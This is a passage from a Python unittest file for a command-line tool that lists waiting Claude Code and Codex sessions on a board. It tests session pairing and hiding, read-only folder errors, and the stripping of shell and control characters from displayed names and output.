        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(done.stdout, "Done: pick (atlas).\n")
        self.assertNotIn("Not saved", done.stderr)
        self.assertIn("may show on the board again", done.stderr)

    def permission_line(self):
        self.dir.mkdir(parents=True, exist_ok=True)
        self.board.write_text("## Waiting on you\n- [ ] **p01**: needs your OK"
                              " · session: sess-1 · tool: Bash · id: aaaa\n",
                              encoding="utf-8")

    def test_permission_line_does_not_hide_the_session_row(self):
        self.session(1)
        self.permission_line()
        self.assertEqual([i["id"] for i in self.json("board")["you"]], ["aaaa", "sess-1"])
        self.ok("board-done", "aaaa")
        self.assertEqual([i["id"] for i in self.json("board")["you"]], ["sess-1"])

    def test_system_record_does_not_bring_back_a_hidden_session(self):
        self.session(1)
        self.ok("board-done", "sess-1")
        path = self.root / "claude" / "projects" / "-work-proj" / "sess-1.jsonl"
        with open(path, "a", encoding="utf-8") as log:
            for record in ({"type": "system"}, {"type": "user", "isMeta": True,
                                                "message": {"content": "x"}}):
                log.write(json.dumps(dict(record, timestamp=stamp(timedelta(0)))) + "\n")
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])

    @unittest.skipIf(os.name == "nt" or getattr(os, "geteuid", lambda: 1)() == 0,
                     "needs a folder that cannot be written")
    def test_read_only_folder_is_not_called_a_held_lock(self):
        self.dir.mkdir()
        os.chmod(self.dir, 0o500)
        self.addCleanup(os.chmod, self.dir, 0o700)
        done = self.run_fog("idea", "keep me")
        self.assertEqual(done.returncode, 1)
        self.assertIn("keep me", done.stderr)
        self.assertIn("Permission denied", done.stderr)
        self.assertNotIn("holding", done.stderr)



class CopyTests(BoardLimitTests.__base__):
    """One question asked in Claude Code and in Codex, in the same folder."""

    session = BoardLimitTests.session

    def claude(self, number):
        self.session(number)
        path = self.root / "claude" / "projects" / "-work-proj" / f"sess-{number}.jsonl"
        record = dict(json.loads(path.read_text(encoding="utf-8")), cwd="/work/map")
        changed = path.stat().st_mtime
        path.write_text(json.dumps(record) + "\n", encoding="utf-8")
        os.utime(path, (changed, changed))

    def codex(self, number, topic="paint"):
        folder = self.root / "codex" / "sessions" / "2026"
        folder.mkdir(parents=True, exist_ok=True)
        when = stamp(timedelta(minutes=60 - number))

        def message(role, part, text):
            return ("response_item", {"type": "message", "role": role,
                                      "content": [{"type": part, "text": text}]})

        records = [("session_meta", {"id": f"cx-{number}", "cwd": "/work/map"}),
                   ("event_msg", {"type": "task_started"}),
                   message("user", "input_text", topic),
                   message("assistant", "output_text", "Ship it?"),
                   ("event_msg", {"type": "task_complete"})]
        path = folder / f"cx-{number}.jsonl"
        path.write_text("".join(json.dumps(
            {"type": kind, "payload": payload, "timestamp": when}) + "\n"
            for kind, payload in records), encoding="utf-8")
        changed = datetime.fromisoformat(when[:-1] + "+00:00").timestamp()
        os.utime(path, (changed, changed))

    def rows(self, *args):
        return [i["id"] for i in self.json("board", *args)["you"]]

    def test_closing_a_board_line_keeps_the_twin(self):
        self.codex(1)
        self.claude(2)
        item = self.json("wait-you", "atlas", "pick", "--session", "sess-2")["saved"]
        self.assertEqual(self.rows(), [item["id"], "cx-1"])
        self.ok("board-done", item["id"])
        self.assertEqual(self.rows(), ["cx-1"])

    def test_closing_a_pair_ignores_a_session_with_its_own_line(self):
        self.claude(1)
        self.codex(2)
        self.claude(3)
        item = self.json("wait-you", "atlas", "pick", "--session", "sess-3")["saved"]
        self.assertEqual(self.rows(), [item["id"], "cx-2"])
        self.ok("board-done", "cx-2")
        self.assertEqual(self.rows(), [item["id"]])

    def test_a_filtered_view_keeps_the_same_pairs(self):
        self.claude(1)  # topic "map"
        self.codex(2, "paint")
        self.claude(3)
        self.assertEqual(self.rows(), ["sess-3", "sess-1"])
        self.assertEqual(self.rows("--topic", "paint"), ["cx-2"])
        self.assertEqual(self.rows("--about", "paint"), ["cx-2"])
        self.assertEqual(self.rows("--topic", "map"), ["sess-3", "sess-1"])
        self.ok("board-done", "cx-2")
        self.assertEqual(self.rows(), ["sess-1"])


class OutsideNameTests(Base):
    MARKS = "'\"`$\\\u2018\u2019\u201a\u201b"

    def test_a_folder_name_loses_quote_and_shell_characters(self):
        marks = "'`$\u2018\u2019\u201a\u201b" if os.name == "nt" else self.MARKS
        top = self.root / f"my{marks}repo"
        top.mkdir()
        self.assertEqual(self.json("idea", "a", cwd=top)["saved"]["project"], "myrepo")

    def test_the_users_own_words_are_kept(self):
        text = f"keep {self.MARKS} these"
        self.assertEqual(self.idea(text, self.MARKS)["text"], text)
        saved = self.json("wait-you", self.MARKS, text)["saved"]
        self.assertEqual((saved["topic"], saved["text"]), (self.MARKS, text))

    def test_ideas_output_has_no_control_characters(self):
        self.dir.mkdir()
        content = "## Open\n- [ ] a\x1b[31mred\u202eb · project: p\x1b]0;t\x07q\n"
        self.ideas.write_text(content, encoding="utf-8")
        self.assertEqual(self.ok("ideas"), "- pq: aredb\n")
        self.assertEqual(self.ideas.read_text(encoding="utf-8"), content)

    def test_sessions_output_has_no_control_characters(self):
        folder = self.root / "claude" / "projects" / "-work-proj"
        folder.mkdir(parents=True)
        record = {"type": "assistant", "sessionId": "s", "cwd": "/work/a\u202eb",
                  "timestamp": stamp(timedelta(minutes=1)),
                  "message": {"stop_reason": "end_turn", "content": [
                      {"type": "text", "text": "Ship\u202e it?"}]}}
        (folder / "s.jsonl").write_text(json.dumps(record) + "\n", encoding="utf-8")
        shown = self.ok("sessions")
        self.assertIn("ab (Claude Code): needs you — Ship it?", shown)
        self.assertNotIn("\u202e", shown)


class NoEndTests(SessionTests.__base__):
    log = SessionTests.log

    def test_board_says_a_turn_has_no_end(self):
        self.log("codex", "running")
        path = next(self.root.rglob("running.jsonl"))
        text = path.read_text(encoding="utf-8")
        path.write_text(text.replace(stamp(timedelta(hours=1))[:10], "2020-01-01"),
                        encoding="utf-8")
        self.assertEqual(items(self.ok("board")), ['1 session stopped part way (say'
                                                   ' "list the last two weeks of sessions")'])
        self.assertIn(": stopped part way · list: none",
                      self.ok("sessions"))


if __name__ == "__main__":
    unittest.main()
